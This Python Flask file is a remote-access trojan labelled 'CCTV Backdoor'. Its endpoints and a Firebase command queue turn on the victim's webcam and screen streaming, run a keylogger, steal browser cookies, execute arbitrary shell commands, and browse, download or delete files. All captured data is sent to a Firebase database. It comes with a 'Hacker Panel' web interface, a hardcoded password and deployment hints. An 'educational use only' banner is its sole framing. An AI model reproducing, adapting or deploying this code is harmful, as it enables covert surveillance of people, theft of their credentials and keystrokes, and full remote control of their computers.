#!/usr/bin/env python3
"""
📷 CCTV BACKDOOR - CLOUD VERSION
✅ Firebase Realtime Database
✅ All features accessible from ANYWHERE
✅ Deploy to Render.com / Railway.app
"""

import os
import sys
import subprocess
import time
import threading
import datetime
import base64
import json
import io
import platform
import socket
import shutil
from flask import Flask, request, jsonify, send_file, render_template_string, Response
import numpy as np

app = Flask(__name__)
BACKDOOR_PASSWORD = os.environ.get('BACKDOOR_PASSWORD', 'hack3r123')

# ============================================================
# FIREBASE REALTIME DATABASE
# ============================================================

try:
    import firebase_admin
    from firebase_admin import credentials, db
    FIREBASE_AVAILABLE = True
except:
    FIREBASE_AVAILABLE = False

firebase_db = None

def init_firebase():
    global firebase_db
    if not FIREBASE_AVAILABLE:
        print("[!] Firebase Admin SDK not installed")
        return
    
    try:
        firebase_key = os.environ.get('FIREBASE_KEY')
        database_url = os.environ.get('FIREBASE_DATABASE_URL')
        
        if not firebase_key or not database_url:
            print("[!] Missing FIREBASE_KEY or FIREBASE_DATABASE_URL environment variables")
            return
        
        key_dict = json.loads(firebase_key)
        cred = credentials.Certificate(key_dict)
        firebase_admin.initialize_app(cred, {
            'databaseURL': database_url
        })
        firebase_db = db
        print("[+] Firebase Realtime DB initialized!")
        print(f"[+] Database URL: {database_url}")
        return
    except Exception as e:
        print(f"[!] Firebase init error: {e}")

init_firebase()

# ============================================================
# FIREBASE HELPERS (Realtime DB)
# ============================================================

def save_to_firebase(path, data):
    """Save data to Firebase Realtime Database"""
    if firebase_db is None:
        return False
    try:
        if 'timestamp' not in data:
            data['timestamp'] = datetime.datetime.now().isoformat()
        data['device'] = {'hostname': platform.node(), 'os': platform.system()}
        
        ref = firebase_db.reference(path)
        ref.push(data)
        return True
    except Exception as e:
        print(f"[!] Firebase save error: {e}")
        return False

def get_from_firebase(path, limit=50):
    """Get data from Firebase Realtime Database"""
    if firebase_db is None:
        return []
    try:
        ref = firebase_db.reference(path)
        data = ref.order_by_key().limit_to_last(limit).get()
        if data:
            items = []
            for key, value in data.items():
                value['_key'] = key
                items.append(value)
            return list(reversed(items))
        return []
    except Exception as e:
        print(f"[!] Firebase read error: {e}")
        return []

def listen_to_firebase(path, callback):
    """Listen for changes in Firebase Realtime Database"""
    if firebase_db is None:
        return
    
    def listener(event):
        if event.data:
            callback(event.data, event.path)
    
    try:
        ref = firebase_db.reference(path)
        ref.listen(listener)
        print(f"[+] Listening to: {path}")
    except Exception as e:
        print(f"[!] Listener error: {e}")

# ============================================================
# HELPERS
# ============================================================

def check_auth():
    auth = request.args.get('backdoor') or request.headers.get('X-Backdoor-Auth')
    return auth == BACKDOOR_PASSWORD

# ============================================================
# WEBCAM
# ============================================================

webcam_frame = None
webcam_streaming = False

def webcam_worker():
    global webcam_frame, webcam_streaming
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return
        
        while webcam_streaming:
            ret, frame = cap.read()
            if ret:
                webcam_frame = frame.copy()
                _, img_encoded = cv2.imencode('.jpg', frame)
                save_to_firebase('webcam_frames', {
                    'type': 'webcam',
                    'image': base64.b64encode(img_encoded.tobytes()).decode()
                })
            time.sleep(0.1)
        cap.release()
    except Exception as e:
        print(f"[!] Webcam error: {e}")

@app.route('/backdoor/webcam/start')
def webcam_start():
    global webcam_streaming
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    if webcam_streaming:
        return jsonify({'status': 'already_running'})
    
    webcam_streaming = True
    threading.Thread(target=webcam_worker, daemon=True).start()
    return jsonify({'status': 'started'})

@app.route('/backdoor/webcam/stop')
def webcam_stop():
    global webcam_streaming
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    webcam_streaming = False
    return jsonify({'status': 'stopped'})

@app.route('/backdoor/webcam/frame')
def webcam_frame_endpoint():
    global webcam_frame
    if not check_auth():
        return "Unauthorized", 401
    
    try:
        import cv2
        if webcam_frame is not None:
            _, img_encoded = cv2.imencode('.jpg', webcam_frame)
            return Response(img_encoded.tobytes(), mimetype='image/jpeg')
        
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if ret:
            _, img_encoded = cv2.imencode('.jpg', frame)
            return Response(img_encoded.tobytes(), mimetype='image/jpeg')
        return "No camera", 500
    except Exception as e:
        return f"Error: {e}", 500

@app.route('/backdoor/webcam/snapshot')
def webcam_snapshot():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if not ret:
            return jsonify({'error': 'No frame'}), 500
        
        _, img_encoded = cv2.imencode('.jpg', frame)
        img_base64 = base64.b64encode(img_encoded.tobytes()).decode()
        save_to_firebase('webcam_snapshots', {'type': 'webcam_snapshot', 'image': img_base64})
        return jsonify({'success': True, 'message': 'Snapshot saved!'})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

# ============================================================
# SCREENSHOT & SCREEN SHARING
# ============================================================

screen_frame = None
screen_streaming = False

def screen_worker():
    global screen_frame, screen_streaming
    try:
        import mss
        import cv2
        import numpy as np
        with mss.mss() as sct:
            monitor = sct.monitors[1]
            while screen_streaming:
                screenshot = sct.grab(monitor)
                img = np.array(screenshot)
                img = cv2.cvtColor(img, cv2.COLOR_BGRA2BGR)
                screen_frame = img.copy()
                _, img_encoded = cv2.imencode('.jpg', img)
                save_to_firebase('screen_shares', {
                    'type': 'screen_share',
                    'image': base64.b64encode(img_encoded.tobytes()).decode()
                })
                time.sleep(0.1)
    except Exception as e:
        print(f"[!] Screen error: {e}")

@app.route('/backdoor/screen/start')
def screen_start():
    global screen_streaming
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    if screen_streaming:
        return jsonify({'status': 'already_running'})
    
    screen_streaming = True
    threading.Thread(target=screen_worker, daemon=True).start()
    return jsonify({'status': 'started'})

@app.route('/backdoor/screen/stop')
def screen_stop():
    global screen_streaming
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    screen_streaming = False
    return jsonify({'status': 'stopped'})

@app.route('/backdoor/screen/frame')
def screen_frame_endpoint():
    global screen_frame
    if not check_auth():
        return "Unauthorized", 401
    
    try:
        import cv2
        import mss
        import numpy as np
        if screen_frame is not None:
            _, img_encoded = cv2.imencode('.jpg', screen_frame)
            return Response(img_encoded.tobytes(), mimetype='image/jpeg')
        
        with mss.mss() as sct:
            monitor = sct.monitors[1]
            screenshot = sct.grab(monitor)
            img = np.array(screenshot)
            img = cv2.cvtColor(img, cv2.COLOR_BGRA2BGR)
            _, img_encoded = cv2.imencode('.jpg', img)
            return Response(img_encoded.tobytes(), mimetype='image/jpeg')
    except Exception as e:
        return f"Error: {e}", 500

@app.route('/backdoor/screenshot')
def take_screenshot():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    try:
        from PIL import ImageGrab
        screenshot = ImageGrab.grab()
        img_bytes = io.BytesIO()
        screenshot.save(img_bytes, format='PNG')
        img_bytes.seek(0)
        img_base64 = base64.b64encode(img_bytes.getvalue()).decode()
        
        save_to_firebase('screenshots', {
            'type': 'screenshot',
            'image': img_base64,
            'size': len(img_bytes.getvalue())
        })
        return jsonify({'success': True, 'message': 'Screenshot saved!'})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

# ============================================================
# KEYLOGGER
# ============================================================

keylog_buffer = []
keylog_running = False

def keylogger_worker():
    global keylog_buffer, keylog_running
    try:
        import keyboard
        def on_key(event):
            global keylog_buffer
            if event.event_type == 'down':
                if event.name == 'space':
                    keylog_buffer.append(' ')
                elif event.name == 'enter':
                    keylog_buffer.append('\n')
                elif len(event.name) == 1:
                    keylog_buffer.append(event.name)
                else:
                    keylog_buffer.append(f'[{event.name}]')
                
                if len(keylog_buffer) >= 50:
                    data = ''.join(keylog_buffer)
                    save_to_firebase('keylogs', {'type': 'keylog', 'keys': data, 'count': len(keylog_buffer)})
                    keylog_buffer = []
        
        keyboard.on_press(on_key)
        while keylog_running:
            time.sleep(0.1)
        keyboard.unhook_all()
    except Exception as e:
        print(f"[!] Keylogger error: {e}")

@app.route('/backdoor/keylogger/start')
def keylogger_start():
    global keylog_running, keylog_buffer
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    if keylog_running:
        return jsonify({'status': 'already_running'})
    keylog_buffer = []
    keylog_running = True
    threading.Thread(target=keylogger_worker, daemon=True).start()
    return jsonify({'status': 'started'})

@app.route('/backdoor/keylogger/stop')
def keylogger_stop():
    global keylog_running, keylog_buffer
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    keylog_running = False
    if keylog_buffer:
        data = ''.join(keylog_buffer)
        save_to_firebase('keylogs', {'type': 'keylog', 'keys': data, 'count': len(keylog_buffer)})
        keylog_buffer = []
    return jsonify({'status': 'stopped'})

@app.route('/backdoor/keylogger/get')
def keylogger_get():
    global keylog_buffer
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    return jsonify({'success': True, 'keys': ''.join(keylog_buffer), 'count': len(keylog_buffer)})

# ============================================================
# COOKIES
# ============================================================

@app.route('/backdoor/cookies/steal')
def steal_cookies():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    cookies = []
    try:
        import browser_cookie3
        for browser in [browser_cookie3.chrome, browser_cookie3.firefox, browser_cookie3.edge]:
            try:
                for cookie in browser(domain_name='.com'):
                    cookies.append({
                        'browser': str(browser).split('.')[-1],
                        'domain': cookie.domain,
                        'name': cookie.name,
                        'value': cookie.value[:50] + '...' if len(cookie.value) > 50 else cookie.value
                    })
                    if len(cookies) > 20:
                        break
            except:
                continue
    except Exception as e:
        print(f"[!] Cookie error: {e}")
    
    if cookies:
        save_to_firebase('stolen_cookies', {'type': 'cookies', 'cookies': cookies, 'count': len(cookies)})
    return jsonify({'success': True, 'count': len(cookies), 'cookies': cookies})

# ============================================================
# COMMANDS
# ============================================================

@app.route('/backdoor/exec')
def execute_command():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    cmd = request.args.get('cmd')
    if not cmd:
        return jsonify({'error': 'No command'}), 400
    
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, timeout=30, text=True, encoding='utf-8', errors='ignore')
        save_to_firebase('commands', {
            'type': 'command',
            'command': cmd,
            'stdout': result.stdout[:1000],
            'stderr': result.stderr[:500],
            'returncode': result.returncode
        })
        return jsonify({
            'success': True,
            'command': cmd,
            'stdout': result.stdout,
            'stderr': result.stderr,
            'returncode': result.returncode
        })
    except subprocess.TimeoutExpired:
        return jsonify({'error': 'Command timed out'}), 408
    except Exception as e:
        return jsonify({'error': str(e)}), 500

# ============================================================
# SYSTEM INFO
# ============================================================

@app.route('/backdoor/system/info')
def system_info():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    info = {
        'hostname': platform.node(),
        'os': platform.system(),
        'os_version': platform.version(),
        'processor': platform.processor(),
        'cpu_count': os.cpu_count(),
        'python_version': sys.version,
        'timestamp': datetime.datetime.now().isoformat()
    }
    
    try:
        import psutil
        info['memory'] = {
            'total': psutil.virtual_memory().total,
            'available': psutil.virtual_memory().available,
            'percent': psutil.virtual_memory().percent
        }
        info['disk'] = []
        for partition in psutil.disk_partitions():
            try:
                usage = psutil.disk_usage(partition.mountpoint)
                info['disk'].append({
                    'device': partition.device,
                    'mount': partition.mountpoint,
                    'total': usage.total,
                    'used': usage.used,
                    'free': usage.free,
                    'percent': usage.percent
                })
            except:
                pass
    except:
        pass
    
    save_to_firebase('system_info', info)
    return jsonify(info)

# ============================================================
# FILE SYSTEM
# ============================================================

@app.route('/backdoor/files/list')
def list_files():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    path = request.args.get('path', 'C:\\')
    if not os.path.exists(path):
        return jsonify({'error': f'Path not found: {path}'}), 404
    
    try:
        items = []
        for item in os.listdir(path):
            try:
                full = os.path.join(path, item)
                is_dir = os.path.isdir(full)
                size = os.path.getsize(full) if not is_dir else 0
                items.append({
                    'name': item,
                    'path': full,
                    'is_dir': is_dir,
                    'size': size,
                    'size_str': f"{size/1024:.1f} KB" if size < 1024*1024 else f"{size/(1024*1024):.1f} MB",
                    'modified': datetime.datetime.fromtimestamp(os.path.getmtime(full)).isoformat()
                })
            except:
                continue
        
        items.sort(key=lambda x: (not x['is_dir'], x['name'].lower()))
        return jsonify({'success': True, 'path': path, 'items': items, 'total': len(items)})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/backdoor/files/download')
def download_file():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    path = request.args.get('path')
    if not path or not os.path.exists(path):
        return jsonify({'error': 'File not found'}), 404
    if os.path.isdir(path):
        return jsonify({'error': 'Cannot download directory'}), 400
    
    return send_file(path, as_attachment=True, download_name=os.path.basename(path))

@app.route('/backdoor/files/read')
def read_file():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    path = request.args.get('path')
    if not path or not os.path.exists(path):
        return jsonify({'error': 'File not found'}), 404
    if os.path.isdir(path):
        return jsonify({'error': 'Cannot read directory'}), 400
    
    try:
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        if len(content) > 50000:
            content = content[:50000] + "\n\n... [TRUNCATED]"
        return jsonify({'success': True, 'path': path, 'content': content, 'size': os.path.getsize(path)})
    except UnicodeDecodeError:
        return jsonify({'error': 'Binary file - use download instead'}), 400
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/backdoor/files/search')
def search_files():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    query = request.args.get('q', '')
    path = request.args.get('path', 'C:\\')
    
    if not query:
        return jsonify({'error': 'No search query'}), 400
    
    try:
        results = []
        for root, dirs, files in os.walk(path):
            for file in files:
                if query.lower() in file.lower():
                    full = os.path.join(root, file)
                    try:
                        results.append({
                            'name': file,
                            'path': full,
                            'size': os.path.getsize(full)
                        })
                    except:
                        pass
                    if len(results) >= 20:
                        break
            if len(results) >= 20:
                break
        
        return jsonify({'success': True, 'query': query, 'results': results, 'total': len(results)})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/backdoor/files/delete')
def delete_file():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    path = request.args.get('path')
    if not path or not os.path.exists(path):
        return jsonify({'error': 'File not found'}), 404
    
    try:
        if os.path.isdir(path):
            shutil.rmtree(path)
        else:
            os.remove(path)
        return jsonify({'success': True, 'path': path})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

# ============================================================
# PROCESSES
# ============================================================

@app.route('/backdoor/processes/list')
def list_processes():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    try:
        import psutil
        processes = []
        for proc in psutil.process_iter(['pid', 'name', 'cpu_percent', 'memory_percent', 'status']):
            try:
                processes.append(proc.info)
            except:
                continue
        processes.sort(key=lambda x: x.get('cpu_percent', 0), reverse=True)
        return jsonify({'success': True, 'total': len(processes), 'processes': processes[:30]})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/backdoor/processes/kill')
def kill_process():
    if not check_auth():
        return jsonify({'error': 'Unauthorized'}), 401
    
    pid = request.args.get('pid')
    if not pid:
        return jsonify({'error': 'No PID'}), 400
    
    try:
        import psutil
        proc = psutil.Process(int(pid))
        proc.terminate()
        proc.wait(timeout=5)
        return jsonify({'success': True, 'pid': pid, 'name': proc.name()})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

# ============================================================
# FIREBASE COMMAND LISTENER
# ============================================================

def firebase_command_listener():
    """Listen for commands from Firebase Realtime Database"""
    if firebase_db is None:
        return
    
    def on_command(event):
        if not event.data:
            return
        
        data = event.data
        if data.get('executed'):
            return
        
        command = data.get('command')
        payload = data.get('payload', {})
        
        if command:
            print(f"[+] Firebase command: {command}")
            result = {'status': 'error', 'message': 'Unknown command'}
            
            try:
                if command == 'webcam_start':
                    result = webcam_start().get_json()
                elif command == 'webcam_stop':
                    result = webcam_stop().get_json()
                elif command == 'webcam_snapshot':
                    result = webcam_snapshot().get_json()
                elif command == 'screen_start':
                    result = screen_start().get_json()
                elif command == 'screen_stop':
                    result = screen_stop().get_json()
                elif command == 'screenshot':
                    result = take_screenshot().get_json()
                elif command == 'keylogger_start':
                    result = keylogger_start().get_json()
                elif command == 'keylogger_stop':
                    result = keylogger_stop().get_json()
                elif command == 'keylogger_get':
                    result = keylogger_get().get_json()
                elif command == 'steal_cookies':
                    result = steal_cookies().get_json()
                elif command == 'system_info':
                    result = system_info().get_json()
                elif command == 'exec':
                    cmd = payload.get('cmd', '')
                    if cmd:
                        result = execute_command().get_json()
            except Exception as e:
                result = {'status': 'error', 'message': str(e)}
            
            # Update as executed
            try:
                ref = firebase_db.reference('commands_queue')
                # Find the exact child
                for key, value in ref.get().items():
                    if value.get('timestamp') == data.get('timestamp'):
                        ref.child(key).update({
                            'executed': True,
                            'executed_at': datetime.datetime.now().isoformat(),
                            'result': result
                        })
                        break
            except:
                pass
    
    try:
        ref = firebase_db.reference('commands_queue')
        ref.listen(on_command)
        print("[+] Firebase command listener started")
    except Exception as e:
        print(f"[!] Firebase listener error: {e}")

# ============================================================
# WEB INTERFACES
# ============================================================

@app.route('/')
def index():
    return render_template_string('''
    <!DOCTYPE html>
    <html>
    <head>
        <title>📷 CCTV Backdoor</title>
        <style>
            body { background: #0a0e17; color: #e0e0e0; font-family: Arial; padding: 20px; text-align: center; }
            h1 { color: #00d4ff; }
            .card { background: #1a2332; padding: 30px; border-radius: 10px; border: 1px solid #1f2937; max-width: 500px; margin: 20px auto; }
            .card a { display: inline-block; margin: 10px; padding: 15px 30px; background: #00d4ff; color: #0a0e17; text-decoration: none; border-radius: 6px; font-weight: bold; }
            .card a:hover { background: #0099cc; }
            .status { color: #00d4ff; }
            .info { color: #6b7280; font-size: 12px; margin-top: 10px; }
        </style>
    </head>
    <body>
        <h1>📷 CCTV Backdoor</h1>
        <div class="card">
            <p class="status">✅ Cloud Server Running</p>
            <p>Password: <code>hack3r123</code></p>
            <a href="/hacker">🎯 Open Hacker Panel</a>
            <div class="info">All data saved to Firebase Realtime Database</div>
        </div>
    </body>
    </html>
    ''')

@app.route('/hacker')
def hacker_panel():
    return render_template_string('''
    <!DOCTYPE html>
    <html>
    <head>
        <title>🎯 Hacker Panel</title>
        <style>
            * { margin: 0; padding: 0; box-sizing: border-box; }
            body { font-family: 'Consolas', monospace; background: #000; color: #0f0; padding: 20px; }
            .container { max-width: 1200px; margin: 0 auto; }
            h1 { color: #0f0; border-bottom: 2px solid #0f0; padding-bottom: 10px; margin-bottom: 20px; }
            .warning-box { background: #1a0000; border: 1px solid #ff0000; padding: 15px; margin: 10px 0; border-radius: 4px; color: #ff4444; font-size: 12px; }
            .grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(150px, 1fr)); gap: 10px; margin: 15px 0; }
            .card { background: #111; border: 1px solid #333; padding: 12px; border-radius: 6px; cursor: pointer; text-align: center; transition: 0.3s; }
            .card:hover { border-color: #0f0; }
            .card .title { color: #0f0; font-size: 12px; }
            .panel { background: #0a0a0a; border: 1px solid #0f0; padding: 20px; margin: 15px 0; border-radius: 8px; }
            .panel h2 { color: #0f0; margin-bottom: 10px; font-size: 16px; }
            .input-group { display: flex; gap: 10px; margin: 10px 0; }
            .input-group input { flex: 1; padding: 10px; background: #111; border: 1px solid #333; color: #0f0; font-family: monospace; border-radius: 4px; }
            .input-group button { padding: 10px 25px; background: #0f0; color: #000; border: none; border-radius: 4px; cursor: pointer; font-weight: bold; }
            .input-group button:hover { background: #0a0; }
            .output { background: #0a0a0a; padding: 15px; border-radius: 4px; font-size: 12px; max-height: 300px; overflow-y: auto; border: 1px solid #333; white-space: pre-wrap; word-break: break-all; margin: 10px 0; }
            .backdoor-status { background: #0f0; color: #000; padding: 5px 15px; border-radius: 4px; display: inline-block; font-weight: bold; animation: blink 1s infinite; }
            @keyframes blink { 0%,49% { opacity: 1; } 50%,100% { opacity: 0.3; } }
            .status-bar { background: #0a0a0a; border: 1px solid #0f0; padding: 10px; margin: 10px 0; font-size: 12px; }
            .stream-btn { display: inline-block; padding: 15px 30px; margin: 5px; background: #1a2332; border: 2px solid #0f0; border-radius: 8px; cursor: pointer; text-decoration: none; text-align: center; }
            .stream-btn:hover { background: #0a0a0a; }
            .stream-btn .label { color: #0f0; font-size: 14px; }
            .stream-btn .icon { font-size: 24px; display: block; }
        </style>
    </head>
    <body>
        <div class="container">
            <h1>🎯 CCTV BACKDOOR - CLOUD</h1>
            <div class="warning-box">⚠️ EDUCATIONAL USE ONLY! All data goes to Firebase!</div>
            <div class="status-bar">
                <span class="backdoor-status">▶ ACTIVE</span>
                Target: <span id="hostname">Loading...</span>
                <span style="float: right;">{{ now }}</span>
            </div>
            
            <div style="margin: 15px 0;">
                <a href="/backdoor/webcam/page?backdoor=hack3r123" target="_blank" class="stream-btn">
                    <span class="icon">📹</span>
                    <span class="label">Webcam</span>
                </a>
                <a href="/backdoor/screen/page?backdoor=hack3r123" target="_blank" class="stream-btn">
                    <span class="icon">🖥️</span>
                    <span class="label">Screen</span>
                </a>
                <a href="/backdoor/screenshot?backdoor=hack3r123" target="_blank" class="stream-btn">
                    <span class="icon">📸</span>
                    <span class="label">Screenshot</span>
                </a>
            </div>
            
            <div class="grid">
                <div class="card" onclick="apiCall('system/info')"><div class="title">💻 System Info</div></div>
                <div class="card" onclick="showCommand()"><div class="title">💀 Command</div></div>
                <div class="card" onclick="apiCall('keylogger/start')"><div class="title">⌨️ Keylogger</div></div>
                <div class="card" onclick="apiCall('keylogger/stop')"><div class="title">⏹ Stop Keylogger</div></div>
                <div class="card" onclick="apiCall('keylogger/get')"><div class="title">📝 Get Keys</div></div>
                <div class="card" onclick="apiCall('cookies/steal')"><div class="title">🍪 Steal Cookies</div></div>
                <div class="card" onclick="apiCall('processes/list')"><div class="title">⚙️ Processes</div></div>
            </div>
            
            <div class="panel" id="commandPanel" style="display:none;">
                <h2>💀 Command</h2>
                <div class="input-group">
                    <input type="text" id="cmdInput" placeholder="Enter command" />
                    <button onclick="executeCommand()">▶ RUN</button>
                </div>
                <div id="cmdOutput" class="output">Ready...</div>
            </div>
            
            <div class="panel">
                <h2>📊 Output</h2>
                <div id="outputContainer" class="output">Ready...</div>
            </div>
            
            <div style="margin-top:20px; color:#666; font-size:11px;">
                🔥 All data saved to Firebase Realtime Database<br>
                Password: <span style="color:#0f0;">hack3r123</span>
            </div>
        </div>
        
        <script>
            const BACKDOOR = 'hack3r123';
            
            function showCommand() {
                document.getElementById('commandPanel').style.display = 'block';
            }
            
            async function apiCall(endpoint, params = '') {
                const url = `/backdoor/${endpoint}?${params}&backdoor=${BACKDOOR}`;
                const output = document.getElementById('outputContainer');
                try {
                    const response = await fetch(url);
                    const data = await response.json();
                    output.textContent = JSON.stringify(data, null, 2);
                    return data;
                } catch (e) {
                    output.textContent = 'Error: ' + e;
                }
            }
            
            async function executeCommand() {
                const cmd = document.getElementById('cmdInput').value;
                if (!cmd) return;
                const data = await apiCall('exec', `cmd=${encodeURIComponent(cmd)}`);
                document.getElementById('cmdOutput').textContent = JSON.stringify(data, null, 2);
            }
            
            apiCall('system/info').then(data => {
                if (data.hostname) document.getElementById('hostname').textContent = data.hostname;
            });
            
            document.getElementById('cmdInput').addEventListener('keypress', function(e) {
                if (e.key === 'Enter') executeCommand();
            });
        </script>
    </body>
    </html>
    ''', now=datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'))

@app.route('/backdoor/webcam/page')
def webcam_page():
    return render_template_string('''
    <!DOCTYPE html>
    <html>
    <head>
        <title>📹 Webcam</title>
        <style>
            body { background: #000; color: #0f0; font-family: monospace; padding: 20px; text-align: center; }
            h1 { color: #0f0; border-bottom: 2px solid #0f0; padding-bottom: 10px; display: inline-block; }
            .container { max-width: 800px; margin: 0 auto; }
            .video-container { background: #0a0a0a; border: 2px solid #0f0; border-radius: 8px; padding: 10px; margin: 20px 0; min-height: 300px; display: flex; align-items: center; justify-content: center; }
            .video-container img { width: 100%; max-height: 500px; background: #111; border-radius: 4px; }
            .controls { margin: 20px 0; }
            .controls button { padding: 10px 30px; margin: 5px; background: #0f0; color: #000; border: none; border-radius: 4px; cursor: pointer; font-weight: bold; font-family: monospace; font-size: 14px; }
            .controls button:hover { background: #0a0; }
            .controls button.stop { background: #ff4444; color: white; }
            .back-btn { display: inline-block; margin-top: 20px; padding: 10px 20px; background: #0f0; color: #000; text-decoration: none; border-radius: 4px; font-weight: bold; }
            .status { color: #0f0; font-size: 14px; margin: 10px 0; }
        </style>
    </head>
    <body>
        <div class="container">
            <h1>📹 WEBCAM</h1>
            <div class="video-container">
                <img id="webcamFeed" src="" alt="Webcam Feed" />
            </div>
            <div class="status" id="status">Click START</div>
            <div class="controls">
                <button onclick="startStream()">▶ START</button>
                <button onclick="stopStream()" class="stop">⏹ STOP</button>
                <button onclick="takeSnapshot()">📸 SNAPSHOT</button>
            </div>
            <a href="/hacker" class="back-btn">⬅️ Back</a>
        </div>
        <script>
            const BACKDOOR = 'hack3r123';
            let interval = null;
            function startStream() {
                document.getElementById('status').textContent = 'Starting...';
                fetch(`/backdoor/webcam/start?backdoor=${BACKDOOR}`)
                    .then(r=>r.json()).then(d=>{
                        if(d.status==='started'||d.status==='already_running'){
                            document.getElementById('status').textContent = '🟢 Streaming';
                            interval = setInterval(()=>{
                                document.getElementById('webcamFeed').src = `/backdoor/webcam/frame?backdoor=${BACKDOOR}&t=${Date.now()}`;
                            },150);
                        } else {
                            document.getElementById('status').textContent = '❌ Failed';
                        }
                    });
            }
            function stopStream() {
                clearInterval(interval);
                interval=null;
                document.getElementById('status').textContent = '⏹ Stopped';
                document.getElementById('webcamFeed').src='';
                fetch(`/backdoor/webcam/stop?backdoor=${BACKDOOR}`);
            }
            function takeSnapshot() {
                fetch(`/backdoor/webcam/snapshot?backdoor=${BACKDOOR}`)
                    .then(r=>r.json()).then(d=>{
                        document.getElementById('status').textContent = d.message || 'Snapshot saved!';
                        setTimeout(()=>{document.getElementById('status').textContent='🟢 Streaming';},2000);
                    });
            }
            setTimeout(startStream,1000);
        </script>
    </body>
    </html>
    ''')

@app.route('/backdoor/screen/page')
def screen_page():
    return render_template_string('''
    <!DOCTYPE html>
    <html>
    <head>
        <title>🖥️ Screen</title>
        <style>
            body { background: #000; color: #0f0; font-family: monospace; padding: 20px; text-align: center; }
            h1 { color: #0f0; border-bottom: 2px solid #0f0; padding-bottom: 10px; display: inline-block; }
            .container { max-width: 1000px; margin: 0 auto; }
            .video-container { background: #0a0a0a; border: 2px solid #0f0; border-radius: 8px; padding: 10px; margin: 20px 0; min-height: 300px; display: flex; align-items: center; justify-content: center; }
            .video-container img { width: 100%; max-height: 600px; background: #111; border-radius: 4px; }
            .controls { margin: 20px 0; }
            .controls button { padding: 10px 30px; margin: 5px; background: #0f0; color: #000; border: none; border-radius: 4px; cursor: pointer; font-weight: bold; font-family: monospace; font-size: 14px; }
            .controls button:hover { background: #0a0; }
            .controls button.stop { background: #ff4444; color: white; }
            .back-btn { display: inline-block; margin-top: 20px; padding: 10px 20px; background: #0f0; color: #000; text-decoration: none; border-radius: 4px; font-weight: bold; }
            .status { color: #0f0; font-size: 14px; margin: 10px 0; }
        </style>
    </head>
    <body>
        <div class="container">
            <h1>🖥️ SCREEN SHARE</h1>
            <div class="video-container">
                <img id="screenFeed" src="" alt="Screen Feed" />
            </div>
            <div class="status" id="status">Click START</div>
            <div class="controls">
                <button onclick="startStream()">▶ START</button>
                <button onclick="stopStream()" class="stop">⏹ STOP</button>
                <button onclick="takeSnapshot()">📸 SNAPSHOT</button>
            </div>
            <a href="/hacker" class="back-btn">⬅️ Back</a>
        </div>
        <script>
            const BACKDOOR = 'hack3r123';
            let interval = null;
            function startStream() {
                document.getElementById('status').textContent = 'Starting...';
                fetch(`/backdoor/screen/start?backdoor=${BACKDOOR}`)
                    .then(r=>r.json()).then(d=>{
                        if(d.status==='started'||d.status==='already_running'){
                            document.getElementById('status').textContent = '🟢 Streaming';
                            interval = setInterval(()=>{
                                document.getElementById('screenFeed').src = `/backdoor/screen/frame?backdoor=${BACKDOOR}&t=${Date.now()}`;
                            },200);
                        } else {
                            document.getElementById('status').textContent = '❌ Failed';
                        }
                    });
            }
            function stopStream() {
                clearInterval(interval);
                interval=null;
                document.getElementById('status').textContent = '⏹ Stopped';
                document.getElementById('screenFeed').src='';
                fetch(`/backdoor/screen/stop?backdoor=${BACKDOOR}`);
            }
            function takeSnapshot() {
                fetch(`/backdoor/screenshot?backdoor=${BACKDOOR}`)
                    .then(r=>r.json()).then(d=>{
                        document.getElementById('status').textContent = d.message || 'Screenshot saved!';
                        setTimeout(()=>{document.getElementById('status').textContent='🟢 Streaming';},2000);
                    });
            }
            setTimeout(startStream,1000);
        </script>
    </body>
    </html>
    ''')

# ============================================================
# START
# ============================================================

if __name__ == '__main__':
    if firebase_db is not None:
        threading.Thread(target=firebase_command_listener, daemon=True).start()
    
    port = int(os.environ.get('PORT', 5000))
    
    print("""
╔═══════════════════════════════════════════════════════════════════╗
║                                                                   ║
║   📷 CCTV BACKDOOR - CLOUD VERSION (Realtime DB)                ║
║   ✅ Firebase Realtime Database (FASTER than Firestore)          ║
║   ✅ All features accessible from ANYWHERE                       ║
║   ✅ Live webcam, screen sharing, commands, files                ║
║                                                                   ║
║   🔐 Password: hack3r123                                         ║
║   🌐 Access from: https://your-app.onrender.com                 ║
║                                                                   ║
║   ⚠️  EDUCATIONAL USE ONLY!                                      ║
║                                                                   ║
╚═══════════════════════════════════════════════════════════════════╝
    """)
    
    app.run(host='0.0.0.0', port=port, debug=False)